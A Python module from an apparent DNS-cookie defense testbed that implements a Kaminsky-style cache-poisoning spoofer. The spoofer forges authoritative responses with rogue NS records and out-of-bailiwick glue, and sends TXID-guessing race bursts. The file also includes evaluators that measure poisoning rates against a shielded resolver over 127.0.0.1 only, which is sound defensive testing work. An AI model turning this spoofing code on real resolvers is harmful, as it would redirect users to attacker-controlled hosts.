"""
Red Engine: Kaminsky Fast-Race DNS Cache Poisoning Spoofer, Out-of-Bailiwick
Glue Injector, and Isolated 127.0.0.1 Loopback UDP Race Harness.
"""

from __future__ import annotations

import os
import random
import socket
import threading
import time
from typing import Dict, List, Optional, Tuple

from dns_cookie_race_shield.blue_engine.dns_codec import DnsWireCodec
from dns_cookie_race_shield.blue_engine.dns_shield import (
    AuthoritativeCookieServer,
    BailiwickFilter,
    DnsCookieEngine,
    ShieldedRecursiveResolver,
)
from dns_cookie_race_shield.models import (
    DefenseProfile,
    DnsClass,
    DnsMessage,
    DnsQuestion,
    DnsRcode,
    DnsRecordType,
    DnsResourceRecord,
    EdnsCookieOption,
    PendingQueryState,
    RaceAttackReport,
    RejectionReason,
)


class KaminskyRaceSpoofer:
    """
    Crafts Kaminsky-style subdomain delegation poisoning packets and races them
    against legitimate authoritative responses.
    """

    def __init__(
        self,
        zone_apex: str = "target.example",
        attacker_ip: str = "198.51.100.66",
        rogue_ns_in_bailiwick: str = "ns1.target.example",
        rogue_ns_out_bailiwick: str = "ns-evil.attacker.invalid",
        seed: int = 1337,
    ) -> None:
        self.zone_apex = BailiwickFilter.canonicalize(zone_apex)
        self.attacker_ip = attacker_ip
        self.rogue_ns_in_bailiwick = rogue_ns_in_bailiwick
        self.rogue_ns_out_bailiwick = rogue_ns_out_bailiwick
        self.rng = random.Random(seed)

    def craft_poison_response(
        self,
        qname: str,
        txid: int,
        qtype: int = DnsRecordType.A,
        out_of_bailiwick: bool = False,
        forged_cookie: Optional[EdnsCookieOption] = None,
        tc: bool = False,
    ) -> bytes:
        ns_target = self.rogue_ns_out_bailiwick if out_of_bailiwick else self.rogue_ns_in_bailiwick
        additionals: List[DnsResourceRecord] = [
            DnsResourceRecord(
                name=ns_target,
                rtype=DnsRecordType.A,
                rclass=DnsClass.IN,
                ttl=86400,
                parsed_value=self.attacker_ip,
            )
        ]
        if forged_cookie is not None:
            additionals.append(DnsWireCodec.build_opt_rr(cookie=forged_cookie))

        msg = DnsMessage(
            txid=txid & 0xFFFF,
            is_response=True,
            aa=True,
            tc=tc,
            rd=True,
            rcode=DnsRcode.NOERROR,
            questions=[DnsQuestion(qname=qname, qtype=qtype, qclass=DnsClass.IN)],
            answers=[
                DnsResourceRecord(
                    name=qname,
                    rtype=qtype,
                    rclass=DnsClass.IN,
                    ttl=86400,
                    parsed_value=self.attacker_ip,
                )
            ],
            authorities=[
                DnsResourceRecord(
                    name=self.zone_apex,
                    rtype=DnsRecordType.NS,
                    rclass=DnsClass.IN,
                    ttl=86400,
                    parsed_value=ns_target,
                )
            ],
            additionals=additionals,
        )
        return DnsWireCodec.encode(msg)

    def generate_race_burst(
        self,
        canonical_qname: str,
        target_port: int,
        burst_count: int,
        txid_hint: Optional[int] = None,
        txid_window: int = 64,
        out_of_bailiwick: bool = False,
        include_forged_cookie: bool = False,
        oracle_exact_txid_and_port: Optional[int] = None,
        qtype: int = DnsRecordType.A,
        forged_tc: bool = False,
    ) -> List[Tuple[bytes, int]]:
        """
        Generates a burst of spoofed packets: [(wire_bytes, dest_port), ...].
        When txid_hint is provided (modeling predictable sequential baseline TXIDs),
        guesses concentrate near txid_hint; otherwise guesses span 16-bit TXIDs.
        """
        packets: List[Tuple[bytes, int]] = []
        for idx in range(burst_count):
            if oracle_exact_txid_and_port is not None and idx == 0:
                txid = oracle_exact_txid_and_port
                dport = target_port
            elif txid_hint is not None:
                txid = (txid_hint + (idx % txid_window)) & 0xFFFF
                dport = target_port
            else:
                txid = self.rng.randrange(0, 65536)
                dport = target_port if idx % 4 == 0 else self.rng.randrange(1024, 65536)

            forged_cookie = (
                EdnsCookieOption(client_cookie=os.urandom(8), server_cookie=os.urandom(16))
                if include_forged_cookie
                else None
            )
            pkt = self.craft_poison_response(
                qname=canonical_qname,
                txid=txid,
                qtype=qtype,
                out_of_bailiwick=out_of_bailiwick,
                forged_cookie=forged_cookie,
                tc=(forged_tc and idx % 3 == 0),
            )
            packets.append((pkt, dport))
        return packets


class DnsRaceEvaluator:
    """Executes deterministic Kaminsky fast-race evaluations across DefenseProfile tiers."""

    @staticmethod
    def run_kaminsky_race_sweep(
        profile: DefenseProfile,
        trials: int = 100,
        spoofs_per_trial: int = 64,
        oracle_tuple_leak: bool = False,
        out_of_bailiwick: bool = False,
        cookie_algorithm: str = "siphash24",
    ) -> RaceAttackReport:
        auth_cookie_engine = DnsCookieEngine(algorithm=cookie_algorithm)
        auth = AuthoritativeCookieServer(
            zone_apex="target.example",
            server_ip="127.0.0.1",
            ns_name="ns1.target.example",
            ns_ip="192.0.2.53",
            default_a_ip="192.0.2.100",
            cookie_engine=auth_cookie_engine,
            require_server_cookie=(profile == DefenseProfile.FULL_COOKIE_SHIELD),
        )
        resolver = ShieldedRecursiveResolver(
            profile=profile,
            client_cookie_engine=DnsCookieEngine(algorithm=cookie_algorithm),
            client_ip="127.0.0.1",
        )
        spoofer = KaminskyRaceSpoofer(zone_apex="target.example", seed=42)

        poisoned_trials = 0
        legit_resolved = 0
        latencies: List[float] = []
        total_spoofs = 0

        for i in range(trials):
            qname = f"k{i}.target.example"
            state, query_wire = resolver.build_outbound_query(
                qname=qname,
                qtype=DnsRecordType.A,
                server_ip="127.0.0.1",
                server_port=53,
                zone_apex="target.example",
            )

            txid_hint = (state.txid - 8) & 0xFFFF if profile == DefenseProfile.BASELINE_STATIC else None
            oracle_txid = state.txid if oracle_tuple_leak else None
            burst = spoofer.generate_race_burst(
                canonical_qname=state.canonical_qname,
                target_port=state.src_port,
                burst_count=spoofs_per_trial,
                txid_hint=txid_hint,
                out_of_bailiwick=out_of_bailiwick,
                include_forged_cookie=(profile == DefenseProfile.FULL_COOKIE_SHIELD),
                oracle_exact_txid_and_port=oracle_txid,
            )

            trial_poisoned = False
            for pkt, dport in burst:
                total_spoofs += 1
                dec = resolver.process_inbound_wire(
                    pkt,
                    dest_port=dport,
                    src_ip="127.0.0.1",
                    src_port=53,
                    is_poisoned_injection=True,
                )
                latencies.append(dec.latency_us)
                if dec.accepted:
                    trial_poisoned = True
                    break

            if trial_poisoned:
                poisoned_trials += 1
                continue

            # Legitimate authoritative response arrives (and completes BADCOOKIE retry if challenged)
            resp_wire = auth.handle_query_wire(query_wire, client_ip="127.0.0.1")
            dec = resolver.process_inbound_wire(
                resp_wire,
                dest_port=state.src_port,
                src_ip="127.0.0.1",
                src_port=53,
                is_poisoned_injection=False,
            )
            latencies.append(dec.latency_us)
            if dec.badcookie_retry_needed:
                retry_state, retry_wire = resolver.rebuild_badcookie_retry(state)
                retry_resp = auth.handle_query_wire(retry_wire, client_ip="127.0.0.1")
                dec = resolver.process_inbound_wire(
                    retry_resp,
                    dest_port=retry_state.src_port,
                    src_ip="127.0.0.1",
                    src_port=53,
                    is_poisoned_injection=False,
                )
                latencies.append(dec.latency_us)

            if dec.accepted:
                legit_resolved += 1

        lat_sorted = sorted(latencies) if latencies else [0.0]
        p99_idx = min(len(lat_sorted) - 1, int(0.99 * (len(lat_sorted) - 1)))
        return RaceAttackReport(
            profile=profile.value,
            trials=trials,
            spoof_packets_per_trial=spoofs_per_trial,
            total_spoofs_sent=total_spoofs,
            poisoned_trials=poisoned_trials,
            poison_rate_pct=(poisoned_trials / trials * 100.0) if trials else 0.0,
            legitimate_resolved=legit_resolved,
            badcookie_recoveries=resolver.telemetry.badcookie_recoveries,
            mean_validation_us=sum(latencies) / len(latencies) if latencies else 0.0,
            p99_validation_us=lat_sorted[p99_idx],
            rejected_breakdown=dict(resolver.telemetry.rejected_by_reason),
        )


class IsolatedLoopbackDnsHarness:
    """
    Executes a live kernel 127.0.0.1 UDP socket race between an authoritative responder,
    a shielded recursive resolver, and a concurrent spoof injector on private high ports.
    Never modifies host routing, wlo1, or /etc/resolv.conf.
    """

    @staticmethod
    def run_live_loopback_race(
        profile: DefenseProfile = DefenseProfile.FULL_COOKIE_SHIELD,
        trials: int = 40,
        spoofs_per_trial: int = 32,
        cookie_algorithm: str = "siphash24",
    ) -> RaceAttackReport:
        auth_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        auth_sock.bind(("127.0.0.1", 0))
        auth_port = auth_sock.getsockname()[1]

        res_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        res_sock.bind(("127.0.0.1", 0))
        res_sock.settimeout(0.5)
        res_port = res_sock.getsockname()[1]

        spoof_sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)

        auth = AuthoritativeCookieServer(
            zone_apex="target.example",
            server_ip="127.0.0.1",
            ns_name="ns1.target.example",
            ns_ip="192.0.2.53",
            default_a_ip="192.0.2.100",
            cookie_engine=DnsCookieEngine(algorithm=cookie_algorithm),
            require_server_cookie=(profile == DefenseProfile.FULL_COOKIE_SHIELD),
        )
        resolver = ShieldedRecursiveResolver(
            profile=profile,
            client_cookie_engine=DnsCookieEngine(algorithm=cookie_algorithm),
            client_ip="127.0.0.1",
        )
        spoofer = KaminskyRaceSpoofer(zone_apex="target.example", seed=99)

        stop_event = threading.Event()

        def _auth_loop() -> None:
            auth_sock.settimeout(0.05)
            while not stop_event.is_set():
                try:
                    data, addr = auth_sock.recvfrom(4096)
                except socket.timeout:
                    continue
                except OSError:
                    break
                # Brief processing yield so spoofer packets race into res_sock first
                time.sleep(0.0002)
                reply = auth.handle_query_wire(data, client_ip=addr[0])
                auth_sock.sendto(reply, addr)

        auth_thread = threading.Thread(target=_auth_loop, daemon=True)
        auth_thread.start()

        poisoned_trials = 0
        legit_resolved = 0
        latencies: List[float] = []
        total_spoofs = 0

        try:
            for i in range(trials):
                qname = f"live{i}.target.example"
                state, query_wire = resolver.build_outbound_query(
                    qname=qname,
                    qtype=DnsRecordType.A,
                    server_ip="127.0.0.1",
                    server_port=auth_port,
                    zone_apex="target.example",
                )
                # Bind logical port to actual isolated loopback UDP socket port for wire delivery
                resolver.pending.pop((state.txid, state.src_port, state.canonical_qname, state.qtype), None)
                state.src_port = res_port
                resolver.pending[(state.txid, res_port, state.canonical_qname, state.qtype)] = state

                txid_hint = (state.txid - 4) & 0xFFFF if profile == DefenseProfile.BASELINE_STATIC else None
                burst = spoofer.generate_race_burst(
                    canonical_qname=state.canonical_qname,
                    target_port=res_port,
                    burst_count=spoofs_per_trial,
                    txid_hint=txid_hint,
                    include_forged_cookie=(profile == DefenseProfile.FULL_COOKIE_SHIELD),
                )
                for pkt, _ in burst:
                    spoof_sock.sendto(pkt, ("127.0.0.1", res_port))
                    total_spoofs += 1

                res_sock.sendto(query_wire, ("127.0.0.1", auth_port))

                trial_done = False
                deadline = time.monotonic() + 1.0
                while not trial_done and time.monotonic() < deadline:
                    pkt, addr = res_sock.recvfrom(4096)
                    is_auth = addr[1] == auth_port
                    dec = resolver.process_inbound_wire(
                        pkt,
                        dest_port=res_port,
                        src_ip=addr[0],
                        src_port=auth_port if not is_auth else addr[1],
                        is_poisoned_injection=not is_auth,
                    )
                    latencies.append(dec.latency_us)
                    if dec.badcookie_retry_needed:
                        retry_state, retry_wire = resolver.rebuild_badcookie_retry(state)
                        resolver.pending.pop(
                            (retry_state.txid, retry_state.src_port, retry_state.canonical_qname, retry_state.qtype),
                            None,
                        )
                        retry_state.src_port = res_port
                        resolver.pending[(retry_state.txid, res_port, retry_state.canonical_qname, retry_state.qtype)] = retry_state
                        state = retry_state
                        res_sock.sendto(retry_wire, ("127.0.0.1", auth_port))
                    elif dec.accepted:
                        if not is_auth:
                            poisoned_trials += 1
                        else:
                            legit_resolved += 1
                        trial_done = True
                # Drain any straggling spoof packets for this trial
                res_sock.settimeout(0.002)
                while True:
                    try:
                        res_sock.recvfrom(4096)
                    except socket.timeout:
                        break
                res_sock.settimeout(0.5)
        finally:
            stop_event.set()
            auth_thread.join(timeout=1.0)
            auth_sock.close()
            res_sock.close()
            spoof_sock.close()

        lat_sorted = sorted(latencies) if latencies else [0.0]
        p99_idx = min(len(lat_sorted) - 1, int(0.99 * (len(lat_sorted) - 1)))
        return RaceAttackReport(
            profile=profile.value,
            trials=trials,
            spoof_packets_per_trial=spoofs_per_trial,
            total_spoofs_sent=total_spoofs,
            poisoned_trials=poisoned_trials,
            poison_rate_pct=(poisoned_trials / trials * 100.0) if trials else 0.0,
            legitimate_resolved=legit_resolved,
            badcookie_recoveries=resolver.telemetry.badcookie_recoveries,
            mean_validation_us=sum(latencies) / len(latencies) if latencies else 0.0,
            p99_validation_us=lat_sorted[p99_idx],
            rejected_breakdown=dict(resolver.telemetry.rejected_by_reason),
        )
